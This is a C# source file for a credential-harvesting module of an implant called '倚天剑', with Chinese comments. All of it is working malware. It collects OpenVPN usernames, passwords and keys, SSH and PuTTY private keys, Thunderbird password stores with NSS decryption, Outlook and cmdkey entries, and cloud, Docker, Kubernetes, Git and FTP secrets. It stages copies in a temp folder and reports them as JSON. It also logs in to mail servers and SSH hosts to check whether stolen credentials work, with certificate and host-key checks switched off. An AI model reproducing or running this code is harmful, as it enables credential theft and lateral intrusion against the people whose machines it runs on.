// 倚天剑 C# 原生植入体：本地凭据扩展采集（OpenVPN / OpenSSH / 邮箱 / 本地密钥文件）。
//
// 与 Python 轨 cred 能力包的新命令保持同一套语义：
//   vpn        OpenVPN 配置解析 + auth-user-pass / inline 账号密码 + 证书私钥落盘
//   sshkeys    OpenSSH / PuTTY 私钥、config、known_hosts
//   email      Thunderbird 账号配置与密码库（NSS 解密）、Outlook 配置线索
//   secrets    .git-credentials / .aws / .docker / .kube / FileZilla / WinSCP / PuTTY 等
//   credall    以上全部聚合为一份 JSON
//
// 语言限制：csc 4.0 只到 C# 5，禁 async/await、字符串插值、nameof、?.。

using System;
using System.Collections.Generic;
using System.IO;
using System.Net.Security;
using System.Net.Sockets;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using System.Text.RegularExpressions;
using Microsoft.Win32;

namespace Yj
{
    public static class CredsExtra
    {
        static string Str(Dictionary<string, object> a, string k, string dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null) return v.ToString();
            return dflt;
        }

        static void Out(Executor.EmitFn emit, string s)
        {
            emit(Encoding.UTF8.GetBytes(s), true, 0);
        }

        static string Q(string s)
        {
            return "\"" + Util.JsonEscape(s ?? "") + "\"";
        }

        static string JsonList(List<string> items)
        {
            var sb = new StringBuilder();
            sb.Append("[");
            for (int i = 0; i < items.Count; i++)
            {
                if (i > 0) sb.Append(",");
                sb.Append(Q(items[i]));
            }
            sb.Append("]");
            return sb.ToString();
        }

        static string Home()
        {
            string h = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
            if (string.IsNullOrEmpty(h)) h = Environment.GetEnvironmentVariable("USERPROFILE");
            if (string.IsNullOrEmpty(h)) h = Environment.GetEnvironmentVariable("HOME");
            return h ?? "";
        }

        static string StageDir(string sub)
        {
            string d = Path.Combine(Path.GetTempPath(), "yj_creds");
            if (!string.IsNullOrEmpty(sub)) d = Path.Combine(d, sub);
            try { Directory.CreateDirectory(d); } catch (Exception) { }
            return d;
        }

        static string ReadSmall(string path, int limit)
        {
            try
            {
                if (string.IsNullOrEmpty(path) || !File.Exists(path)) return "";
                FileInfo fi = new FileInfo(path);
                if (fi.Length > limit) return "";
                return Encoding.UTF8.GetString(File.ReadAllBytes(path));
            }
            catch (Exception) { return ""; }
        }

        static string StageCopy(string src, string sub)
        {
            try
            {
                if (string.IsNullOrEmpty(src) || !File.Exists(src)) return "";
                string dd = StageDir(sub);
                string pdir = Path.GetFileName(Path.GetDirectoryName(src));
                string bname = pdir + "_" + Path.GetFileName(src);
                bname = bname.Replace(' ', '_');
                string dst = Path.Combine(dd, bname);
                if (Path.GetFullPath(src) != Path.GetFullPath(dst)) File.Copy(src, dst, true);
                return dst;
            }
            catch (Exception) { return ""; }
        }

        static void AddFiles(List<string> outList, HashSet<string> seen, string dir, string pattern)
        {
            try
            {
                if (string.IsNullOrEmpty(dir) || !Directory.Exists(dir)) return;
                foreach (string f in Directory.GetFiles(dir, pattern))
                {
                    string full = Path.GetFullPath(f);
                    if (seen.Add(full)) outList.Add(full);
                }
            }
            catch (Exception) { }
        }

        static bool IsDigits(string s)
        {
            if (string.IsNullOrEmpty(s)) return false;
            for (int i = 0; i < s.Length; i++)
                if (s[i] < '0' || s[i] > '9') return false;
            return true;
        }

        // ============================================================= VPN ==
        static string ParseOvpn(string text, out List<string> remotes, out string proto,
                                out string authFile, out bool inline, out List<string> keyFiles,
                                out string user, out string pass)
        {
            remotes = new List<string>();
            keyFiles = new List<string>();
            proto = ""; authFile = ""; inline = false; user = ""; pass = "";
            var credLines = new List<string>();
            bool inAuth = false;
            string[] lines = text.Split('\n');
            foreach (string raw in lines)
            {
                string s = raw.Trim();
                if (s.Length == 0 || s.StartsWith("#") || s.StartsWith(";")) continue;
                string low = s.ToLowerInvariant();
                if (low.StartsWith("<auth-user-pass")) { inAuth = true; inline = true; continue; }
                if (low.StartsWith("</auth-user-pass")) { inAuth = false; continue; }
                if (inAuth) { credLines.Add(s); continue; }
                string[] p = s.Split(new char[] { ' ', '\t' }, StringSplitOptions.RemoveEmptyEntries);
                if (p.Length == 0) continue;
                string k = p[0].ToLowerInvariant();
                if (k == "remote" && p.Length >= 2)
                {
                    string h = p[1];
                    if (p.Length >= 3 && IsDigits(p[2])) h += ":" + p[2];
                    remotes.Add(h);
                }
                else if (k == "proto" && p.Length >= 2) proto = p[1];
                else if (k == "auth-user-pass") authFile = p.Length > 1 ? p[1] : "";
                else if ((k == "ca" || k == "cert" || k == "key" ||
                          k == "tls-auth" || k == "tls-crypt" || k == "pkcs12") && p.Length > 1)
                    keyFiles.Add(p[1]);
            }
            if (credLines.Count > 0)
            {
                user = credLines[0];
                if (credLines.Count > 1) pass = credLines[1];
            }
            return "";
        }

        static string VpnEntriesJson()
        {
            var sb = new StringBuilder();
            sb.Append("[");
            string home = Home();
            string appdata = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
            string prog = Environment.GetEnvironmentVariable("ProgramFiles") ?? "C:\\Program Files";
            string prog86 = Environment.GetEnvironmentVariable("ProgramFiles(x86)") ?? "C:\\Program Files (x86)";
            string progdata = Environment.GetEnvironmentVariable("ProgramData") ?? "C:\\ProgramData";
            var dirs = new List<string>();
            dirs.Add(Path.Combine(appdata, "OpenVPN\\config"));
            dirs.Add(Path.Combine(home, "OpenVPN\\config"));
            dirs.Add(Path.Combine(prog, "OpenVPN\\config"));
            dirs.Add(Path.Combine(prog86, "OpenVPN\\config"));
            dirs.Add(Path.Combine(progdata, "OpenVPN\\config"));
            var cfgs = new List<string>();
            var seen = new HashSet<string>();
            foreach (string d in dirs)
            {
                AddFiles(cfgs, seen, d, "*.ovpn");
                AddFiles(cfgs, seen, d, "*.conf");
                try
                {
                    if (Directory.Exists(d))
                        foreach (string sub in Directory.GetDirectories(d))
                        {
                            AddFiles(cfgs, seen, sub, "*.ovpn");
                            AddFiles(cfgs, seen, sub, "*.conf");
                        }
                }
                catch (Exception) { }
            }
            int count = 0;
            for (int i = 0; i < cfgs.Count && i < 40; i++)
            {
                string cfg = cfgs[i];
                string text = ReadSmall(cfg, 131072);
                if (text.Length == 0) continue;
                List<string> remotes, keyFiles, staged = new List<string>();
                string proto, authFile, user, pass;
                bool inline;
                ParseOvpn(text, out remotes, out proto, out authFile, out inline,
                          out keyFiles, out user, out pass);
                string st = StageCopy(cfg, "vpn");
                if (st.Length > 0) staged.Add(st);
                if (authFile.Length > 0 && authFile != "<inline>")
                {
                    string ap = Environment.ExpandEnvironmentVariables(authFile);
                    if (!Path.IsPathRooted(ap))
                        ap = Path.Combine(Path.GetDirectoryName(cfg) ?? "", ap);
                    string ct = ReadSmall(ap, 8192);
                    if (ct.Length > 0)
                    {
                        string[] cl = ct.Replace("\r", "").Split('\n');
                        var parts = new List<string>();
                        foreach (string x in cl) if (x.Trim().Length > 0) parts.Add(x.Trim());
                        if (parts.Count > 0) user = parts[0];
                        if (parts.Count > 1) pass = parts[1];
                        authFile = ap;
                    }
                    string sa = StageCopy(ap, "vpn");
                    if (sa.Length > 0) staged.Add(sa);
                }
                foreach (string kf in keyFiles)
                {
                    string kp = Environment.ExpandEnvironmentVariables(kf);
                    if (!Path.IsPathRooted(kp))
                        kp = Path.Combine(Path.GetDirectoryName(cfg) ?? "", kp);
                    string sk = StageCopy(kp, "vpn");
                    if (sk.Length > 0) staged.Add(sk);
                }
                if (count > 0) sb.Append(",");
                sb.Append("{\"config\":").Append(Q(cfg))
                  .Append(",\"remotes\":").Append(JsonList(remotes))
                  .Append(",\"proto\":").Append(Q(proto))
                  .Append(",\"inline_auth\":").Append(inline ? "true" : "false")
                  .Append(",\"auth_file\":").Append(Q(authFile))
                  .Append(",\"username\":").Append(Q(user))
                  .Append(",\"password\":").Append(Q(pass))
                  .Append(",\"staged\":").Append(JsonList(staged)).Append("}");
                count++;
            }
            sb.Append("]");
            return sb.ToString();
        }

        public static string VpnJson()
        {
            return "{\"openvpn\":" + VpnEntriesJson() + ",\"stage\":" +
                   Q(StageDir("vpn")) + "}";
        }

        // ============================================================= SSH ==
        static string SshJson()
        {
            var entries = new StringBuilder();
            entries.Append("[");
            var files = new List<string>();
            var seen = new HashSet<string>();
            string home = Home();
            AddFiles(files, seen, Path.Combine(home, ".ssh"), "*");
            if (home.Length > 0)
            {
                AddFiles(files, seen, Path.Combine(home, "Documents"), "*.ppk");
                AddFiles(files, seen, Path.Combine(home, "Desktop"), "*.ppk");
            }
            var known = new List<string>();
            int count = 0;
            foreach (string fp in files)
            {
                if (count > 160) break;
                string name = Path.GetFileName(fp);
                string low = name.ToLowerInvariant();
                string kind = "other";
                if ((low.StartsWith("id_") && !low.EndsWith(".pub")) ||
                    low.EndsWith(".pem") || low.EndsWith(".key") || low.EndsWith(".ppk"))
                    kind = "private_key";
                else if (low == "config") kind = "config";
                else if (low == "authorized_keys") kind = "authorized_keys";
                else if (low == "known_hosts") kind = "known_hosts";
                string content = "";
                long size = 0;
                try { size = new FileInfo(fp).Length; } catch (Exception) { }
                string text = ReadSmall(fp, 49152);
                if (kind == "private_key" || kind == "config") content = text;
                else if (kind == "authorized_keys") content = text.Length > 2000 ? text.Substring(0, 2000) : text;
                else if (kind == "known_hosts" && text.Length > 0)
                {
                    foreach (string line in text.Split('\n'))
                    {
                        string t = line.Trim();
                        if (t.Length > 0 && !t.StartsWith("#"))
                        {
                            string[] p = t.Split(new char[] { ' ', '\t' }, StringSplitOptions.RemoveEmptyEntries);
                            if (p.Length > 0 && known.Count < 200) known.Add(p[0]);
                        }
                    }
                }
                string staged = "";
                if (kind == "private_key" || kind == "config") staged = StageCopy(fp, "ssh");
                if (count > 0) entries.Append(",");
                entries.Append("{\"path\":").Append(Q(fp))
                       .Append(",\"name\":").Append(Q(name))
                       .Append(",\"kind\":").Append(Q(kind))
                       .Append(",\"size\":").Append(size)
                       .Append(",\"content\":").Append(Q(content))
                       .Append(",\"staged\":").Append(Q(staged)).Append("}");
                count++;
            }
            entries.Append("]");
            return "{\"ssh\":" + entries.ToString() + ",\"known_hosts\":" +
                   JsonList(known) + ",\"stage\":" + Q(StageDir("ssh")) + "}";
        }

        // =========================================================== Email ==
        static string EmailJson()
        {
            var sb = new StringBuilder();
            sb.Append("{\"thunderbird\":[");
            string appdata = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
            string profRoot = Path.Combine(appdata, "Thunderbird\\Profiles");
            int pcount = 0;
            if (Directory.Exists(profRoot))
            {
                string[] profs;
                try { profs = Directory.GetDirectories(profRoot); }
                catch (Exception) { profs = new string[0]; }
                foreach (string pd in profs)
                {
                    var files = new List<string>();
                    string prefs = Path.Combine(pd, "prefs.js");
                    string txt = ReadSmall(prefs, 262144);
                    var acc = new List<string>();
                    if (txt.Length > 0)
                    {
                        Regex re = new Regex("user_pref\\(\"([^\"]+)\",\\s*\"([^\"]*)\"\\);");
                        foreach (Match m in re.Matches(txt))
                        {
                            string k = m.Groups[1].Value.ToLowerInvariant();
                            if ((k.IndexOf("mail.server.") >= 0 || k.IndexOf("mail.account.") >= 0 ||
                                 k.IndexOf("mail.identity.") >= 0) &&
                                (k.IndexOf("hostname") >= 0 || k.IndexOf("user") >= 0 ||
                                 k.IndexOf("email") >= 0 || k.IndexOf("realname") >= 0 ||
                                 k.IndexOf("type") >= 0 || k.IndexOf("directory") >= 0))
                                acc.Add(m.Groups[1].Value + "=" + m.Groups[2].Value);
                        }
                        files.Add(prefs);
                    }
                    foreach (string n in new string[] { "logins.json", "key4.db", "cert9.db" })
                    {
                        string fp = Path.Combine(pd, n);
                        if (File.Exists(fp))
                        {
                            string st = StageCopy(fp, "mail");
                            if (st.Length > 0) files.Add(st);
                        }
                    }
                    if (pcount > 0) sb.Append(",");
                    sb.Append("{\"profile\":").Append(Q(pd))
                      .Append(",\"accounts\":").Append(JsonList(acc))
                      .Append(",\"files\":").Append(JsonList(files)).Append("}");
                    pcount++;
                }
            }
            sb.Append("],\"outlook\":[");
            int ocount = 0;
            try
            {
                using (RegistryKey ok = Registry.CurrentUser.OpenSubKey("Software\\Microsoft\\Office"))
                {
                    if (ok != null)
                    {
                        foreach (string ver in ok.GetSubKeyNames())
                        {
                            string ppath = "Software\\Microsoft\\Office\\" + ver + "\\Outlook\\Profiles";
                            try
                            {
                                using (RegistryKey pk = Registry.CurrentUser.OpenSubKey(ppath))
                                {
                                    if (pk == null) continue;
                                    foreach (string prof in pk.GetSubKeyNames())
                                    {
                                        var vals = new List<string>();
                                        try
                                        {
                                            using (RegistryKey prk = pk.OpenSubKey(prof))
                                            {
                                                if (prk != null)
                                                {
                                                    foreach (string sub in prk.GetSubKeyNames())
                                                    {
                                                        try
                                                        {
                                                            using (RegistryKey ak = prk.OpenSubKey(sub))
                                                            {
                                                                if (ak == null) continue;
                                                                foreach (string n in ak.GetValueNames())
                                                                {
                                                                    string v = Convert.ToString(ak.GetValue(n));
                                                                    string nl = n.ToLowerInvariant();
                                                                    if (!string.IsNullOrEmpty(v) &&
                                                                        (v.IndexOf("@") >= 0 ||
                                                                         nl.IndexOf("mail") >= 0 ||
                                                                         nl.IndexOf("user") >= 0 ||
                                                                         nl.IndexOf("server") >= 0))
                                                                        vals.Add(n + "=" + v);
                                                                }
                                                            }
                                                        }
                                                        catch (Exception) { }
                                                    }
                                                }
                                            }
                                        }
                                        catch (Exception) { }
                                        if (ocount > 0) sb.Append(",");
                                        sb.Append("{\"office\":").Append(Q(ver))
                                          .Append(",\"profile\":").Append(Q(prof))
                                          .Append(",\"values\":").Append(JsonList(vals)).Append("}");
                                        ocount++;
                                    }
                                }
                            }
                            catch (Exception) { }
                        }
                    }
                }
            }
            catch (Exception) { }
            sb.Append("],\"cmdkey_mail\":[");
            var ck = new List<string>();
            try
            {
                string outText = Util.RunCapture("cmdkey.exe", "/list", 8000);
                foreach (string line in outText.Split('\n'))
                {
                    string low = line.ToLowerInvariant();
                    if (low.IndexOf("@") >= 0 || low.IndexOf("mail") >= 0 ||
                        low.IndexOf("outlook") >= 0 || low.IndexOf("live") >= 0 ||
                        low.IndexOf("google") >= 0 || low.IndexOf("imap") >= 0 ||
                        low.IndexOf("smtp") >= 0 || low.IndexOf("exchange") >= 0)
                        ck.Add(line.Trim());
                }
            }
            catch (Exception) { }
            sb.Append(JsonList(ck)).Append("],\"thunderbird_passwords\":");
            string dump = "";
            try { dump = Post.ThunderbirdPass(); } catch (Exception ex) { dump = "FAIL " + ex.Message; }
            sb.Append(Q(dump)).Append("}");
            return sb.ToString();
        }

        // ========================================================= Secrets ==
        static string SecretsJson()
        {
            var entries = new StringBuilder();
            entries.Append("[");
            string home = Home();
            string appdata = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
            var paths = new List<string>();
            string[] rels = new string[] {
                ".gitconfig", ".git-credentials", ".netrc", "_netrc", ".pgpass", ".my.cnf",
                ".npmrc", ".pypirc", ".aws\\credentials", ".aws\\config",
                ".docker\\config.json", ".kube\\config", ".azure\\accessTokens.json",
                "AppData\\Roaming\\FileZilla\\sitemanager.xml",
                "AppData\\Roaming\\FileZilla\\recentservers.xml",
                "AppData\\Roaming\\WinSCP.ini",
                "AppData\\Roaming\\mRemoteNG\\confCons.xml",
                "AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt"
            };
            foreach (string r in rels)
            {
                string p = r.IndexOf(':') >= 0 ? r : Path.Combine(home, r);
                if (File.Exists(p)) paths.Add(p);
            }
            paths.Add(Path.Combine(appdata, "FileZilla\\sitemanager.xml"));
            int count = 0;
            var seen = new HashSet<string>();
            foreach (string fp in paths)
            {
                if (!seen.Add(fp) || !File.Exists(fp)) continue;
                long size = 0;
                try { size = new FileInfo(fp).Length; } catch (Exception) { }
                string content = ReadSmall(fp, 49152);
                string staged = StageCopy(fp, "files");
                if (count > 0) entries.Append(",");
                entries.Append("{\"path\":").Append(Q(fp))
                       .Append(",\"size\":").Append(size)
                       .Append(",\"content\":").Append(Q(content))
                       .Append(",\"staged\":").Append(Q(staged)).Append("}");
                count++;
            }
            try
            {
                using (RegistryKey k = Registry.CurrentUser.OpenSubKey(
                    "Software\\SimonTatham\\PuTTY\\Sessions"))
                {
                    if (k != null)
                    {
                        foreach (string sess in k.GetSubKeyNames())
                        {
                            var vals = new List<string>();
                            try
                            {
                                using (RegistryKey sk = k.OpenSubKey(sess))
                                {
                                    if (sk != null)
                                    {
                                        string[] names = new string[] { "HostName", "UserName",
                                            "PortNumber", "PublicKeyFile", "ProxyHost", "ProxyUsername" };
                                        foreach (string nm in names)
                                        {
                                            object v = sk.GetValue(nm);
                                            if (v != null) vals.Add(nm + "=" + v.ToString());
                                        }
                                    }
                                }
                            }
                            catch (Exception) { }
                            if (count > 0) entries.Append(",");
                            entries.Append("{\"session\":").Append(Q(sess))
                                   .Append(",\"values\":").Append(JsonList(vals)).Append("}");
                            count++;
                        }
                    }
                }
            }
            catch (Exception) { }
            entries.Append("]");
            return "{\"files\":" + entries.ToString() + ",\"stage\":" +
                   Q(StageDir("files")) + "}";
        }

        public static string AdvancedJson()
        {
            return "{\"vpn\":" + VpnJson() + ",\"ssh\":" + SshJson() +
                   ",\"email\":" + EmailJson() + ",\"secrets\":" + SecretsJson() + "}";
        }

        // ==================================================== 登录验证（邮箱 / SSH）==
        static string QuoteImap(string s)
        {
            return "\"" + (s ?? "").Replace("\\", "\\\\").Replace("\"", "\\\"") + "\"";
        }

        static TcpClient ConnTcp(string host, int port, int timeoutMs)
        {
            TcpClient c = new TcpClient();
            c.ReceiveTimeout = 10000;
            c.SendTimeout = 10000;
            IAsyncResult ar = c.BeginConnect(host, port, null, null);
            if (!ar.AsyncWaitHandle.WaitOne(timeoutMs, false) || !c.Connected)
            {
                try { c.Close(); } catch (Exception) { }
                throw new Exception("连接超时 " + host + ":" + port);
            }
            c.EndConnect(ar);
            return c;
        }

        static SslStream WrapTls(Stream st, string host)
        {
            SslStream ssl = new SslStream(st, false,
                new RemoteCertificateValidationCallback(delegate (
                    object sender, X509Certificate cert, X509Chain chain,
                    SslPolicyErrors errs) { return true; }));
            ssl.AuthenticateAsClient(host);
            return ssl;
        }

        static string ReadLineSafe(StreamReader sr)
        {
            try { return sr.ReadLine() ?? ""; }
            catch (Exception) { return ""; }
        }

        static bool Truthy(Dictionary<string, object> args, string key, bool dflt)
        {
            string v = Str(args, key, dflt ? "true" : "false").Trim().ToLowerInvariant();
            return !(v == "0" || v == "false" || v == "no" || v == "off");
        }

        public static string MailTestJson(Dictionary<string, object> args)
        {
            string host = Str(args, "host", "").Trim();
            string user = Str(args, "user", "").Trim();
            string pw = Str(args, "pass", Str(args, "password", ""));
            string proto = Str(args, "proto", "imap").Trim().ToLowerInvariant();
            bool sslOn = Truthy(args, "ssl", true);
            bool ok = false;
            string detail = "";
            if (host.Length == 0 || user.Length == 0 || pw.Length == 0)
            {
                detail = "需要 host=<服务器> user=<账号> pass=<密码> [proto=imap|pop3|smtp]";
            }
            else
            {
                try
                {
                    int portDflt = proto == "imap" ? (sslOn ? 993 : 143) :
                                   (proto == "pop3" ? (sslOn ? 995 : 110) :
                                    (sslOn ? 465 : 587));
                    int port = portDflt;
                    int.TryParse(Str(args, "port", ""), out port);
                    if (port <= 0) port = portDflt;
                    TcpClient c = ConnTcp(host, port, 10000);
                    try
                    {
                        Stream st = c.GetStream();
                        if (proto == "smtp")
                        {
                            if (sslOn && port == 465) st = WrapTls(st, host);
                            StreamReader sr0 = new StreamReader(st, Encoding.ASCII);
                            StreamWriter sw0 = new StreamWriter(st, Encoding.ASCII);
                            sw0.NewLine = "\r\n"; sw0.AutoFlush = true;
                            string g0 = ReadLineSafe(sr0);
                            if (g0.IndexOf("220") < 0) { detail = "SMTP greeting: " + g0; }
                            else
                            {
                                sw0.WriteLine("EHLO yitian.local");
                                string l = ReadLineSafe(sr0);
                                while (l.StartsWith("250-")) l = ReadLineSafe(sr0);
                                if (sslOn && port != 465)
                                {
                                    sw0.WriteLine("STARTTLS");
                                    string r0 = ReadLineSafe(sr0);
                                    if (r0.IndexOf("220") >= 0)
                                    {
                                        st = WrapTls(st, host);
                                        sr0 = new StreamReader(st, Encoding.ASCII);
                                        sw0 = new StreamWriter(st, Encoding.ASCII);
                                        sw0.NewLine = "\r\n"; sw0.AutoFlush = true;
                                        sw0.WriteLine("EHLO yitian.local");
                                        l = ReadLineSafe(sr0);
                                        while (l.StartsWith("250-")) l = ReadLineSafe(sr0);
                                    }
                                }
                                sw0.WriteLine("AUTH LOGIN");
                                string a1 = ReadLineSafe(sr0);
                                if (a1.IndexOf("334") >= 0)
                                {
                                    sw0.WriteLine(Convert.ToBase64String(Encoding.UTF8.GetBytes(user)));
                                    string a2 = ReadLineSafe(sr0);
                                    if (a2.IndexOf("334") >= 0)
                                    {
                                        sw0.WriteLine(Convert.ToBase64String(Encoding.UTF8.GetBytes(pw)));
                                        string a3 = ReadLineSafe(sr0);
                                        ok = a3.IndexOf("235") >= 0;
                                        detail = a3.Trim();
                                    }
                                    else detail = a2.Trim();
                                }
                                else
                                {
                                    sw0.WriteLine("AUTH PLAIN " + Convert.ToBase64String(
                                        Encoding.UTF8.GetBytes("\0" + user + "\0" + pw)));
                                    string a3 = ReadLineSafe(sr0);
                                    ok = a3.IndexOf("235") >= 0;
                                    detail = a3.Trim();
                                }
                                try { sw0.WriteLine("QUIT"); } catch (Exception) { }
                            }
                        }
                        else if (proto == "pop3")
                        {
                            if (sslOn) st = WrapTls(st, host);
                            StreamReader sr0 = new StreamReader(st, Encoding.ASCII);
                            StreamWriter sw0 = new StreamWriter(st, Encoding.ASCII);
                            sw0.NewLine = "\r\n"; sw0.AutoFlush = true;
                            string g0 = ReadLineSafe(sr0);
                            if (g0.StartsWith("+OK"))
                            {
                                sw0.WriteLine("USER " + user);
                                string u1 = ReadLineSafe(sr0);
                                if (u1.StartsWith("+OK"))
                                {
                                    sw0.WriteLine("PASS " + pw);
                                    string p1 = ReadLineSafe(sr0);
                                    ok = p1.StartsWith("+OK");
                                    detail = (ok ? "PASS " : "") + p1.Trim();
                                }
                                else detail = u1.Trim();
                                try { sw0.WriteLine("QUIT"); } catch (Exception) { }
                            }
                            else detail = g0.Trim();
                        }
                        else
                        {
                            if (sslOn) st = WrapTls(st, host);
                            StreamReader sr0 = new StreamReader(st, Encoding.ASCII);
                            StreamWriter sw0 = new StreamWriter(st, Encoding.ASCII);
                            sw0.NewLine = "\r\n"; sw0.AutoFlush = true;
                            string g0 = ReadLineSafe(sr0);
                            sw0.WriteLine("a1 LOGIN " + QuoteImap(user) + " " + QuoteImap(pw));
                            string resp = "";
                            for (int i = 0; i < 8; i++)
                            {
                                string l = ReadLineSafe(sr0);
                                if (l.Length == 0) break;
                                resp = l;
                                if (l.StartsWith("a1 ", StringComparison.OrdinalIgnoreCase)) break;
                            }
                            ok = resp.StartsWith("a1 OK", StringComparison.OrdinalIgnoreCase);
                            detail = (g0 + " | " + resp).Trim();
                            try { sw0.WriteLine("a2 LOGOUT"); } catch (Exception) { }
                        }
                    }
                    finally { try { c.Close(); } catch (Exception) { } }
                }
                catch (Exception ex) { detail = ex.GetType().Name + ": " + ex.Message; }
            }
            return "{\"ok\":" + (ok ? "true" : "false") + ",\"proto\":" + Q(proto) +
                   ",\"host\":" + Q(host) + ",\"user\":" + Q(user) +
                   ",\"detail\":" + Q(detail) + "}";
        }

        static string FindExe(string name)
        {
            try
            {
                string sys = Environment.GetFolderPath(Environment.SpecialFolder.System);
                string p = Path.Combine(sys, "OpenSSH", name);
                if (File.Exists(p)) return p;
                string outp = Util.RunCapture("where.exe", name, 3000);
                foreach (string ln in outp.Split('\n'))
                {
                    string t = ln.Trim();
                    if (t.Length > 0 && File.Exists(t)) return t;
                }
            }
            catch (Exception) { }
            return name;
        }

        public static string SshCheckJson(Dictionary<string, object> args)
        {
            string host = Str(args, "host", "").Trim();
            string user = Str(args, "user", "").Trim();
            string keyp = Str(args, "key", Str(args, "identity", "")).Trim();
            string pw = Str(args, "pass", Str(args, "password", ""));
            string port = Str(args, "port", "22").Trim();
            bool ok = false;
            string method = "";
            string detail = "";
            if (host.Length == 0 || user.Length == 0)
            {
                detail = "需要 host=<主机> user=<用户> [key=<私钥>] [pass=<密码>] [port=22]";
            }
            else
            {
                try
                {
                    keyp = Environment.ExpandEnvironmentVariables(keyp);
                    string marker = "YJ_SSH_OK";
                    string oc = "";
                    if (keyp.Length > 0 && File.Exists(keyp))
                    {
                        string ssh = FindExe("ssh.exe");
                        string devnull = Environment.OSVersion.Platform == PlatformID.Win32NT ? "NUL" : "/dev/null";
                        string a = "-o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=" +
                                   devnull + " -o ConnectTimeout=8 -p " + port + " -i \"" + keyp +
                                   "\" " + user + "@" + host + " \"echo " + marker + "\"";
                        int rc = Util.RunExit(ssh, a, 20000, out oc);
                        ok = rc == 0 && oc.IndexOf(marker, StringComparison.Ordinal) >= 0;
                        method = "key";
                        detail = oc.Trim();
                        if (detail.Length > 400) detail = detail.Substring(detail.Length - 400);
                    }
                    else if (pw.Length > 0)
                    {
                        string plink = FindExe("plink.exe");
                        if (plink != "plink.exe" || File.Exists(plink))
                        {
                            string a = "-batch -pw \"" + pw + "\" -P " + port + " " +
                                       user + "@" + host + " \"echo " + marker + "\"";
                            int rc = Util.RunExit(plink, a, 20000, out oc);
                            ok = rc == 0 && oc.IndexOf(marker, StringComparison.Ordinal) >= 0;
                            method = "plink_password";
                            detail = oc.Trim();
                            if (detail.Length > 400) detail = detail.Substring(detail.Length - 400);
                        }
                        else
                        {
                            detail = "没有可用私钥文件，也未找到 plink（口令登录需要 plink/sshpass）";
                        }
                    }
                    else
                    {
                        detail = "没有可用私钥文件，也未找到 plink（口令登录需要 plink）";
                    }
                }
                catch (Exception ex) { detail = ex.GetType().Name + ": " + ex.Message; }
            }
            return "{\"ok\":" + (ok ? "true" : "false") + ",\"host\":" + Q(host) +
                   ",\"user\":" + Q(user) + ",\"port\":" + Q(port) +
                   ",\"method\":" + Q(method) + ",\"detail\":" + Q(detail) + "}";
        }

        public static void Cmd(string cmd, string cwd, Dictionary<string, object> args,
                               Executor.EmitFn emit)
        {
            if (cmd == "vpn") Out(emit, VpnJson() + "\n");
            else if (cmd == "sshkeys") Out(emit, SshJson() + "\n");
            else if (cmd == "email") Out(emit, EmailJson() + "\n");
            else if (cmd == "secrets") Out(emit, SecretsJson() + "\n");
            else if (cmd == "mailtest") Out(emit, MailTestJson(args) + "\n");
            else if (cmd == "sshcheck") Out(emit, SshCheckJson(args) + "\n");
            else Out(emit, AdvancedJson() + "\n");
        }
    }
}
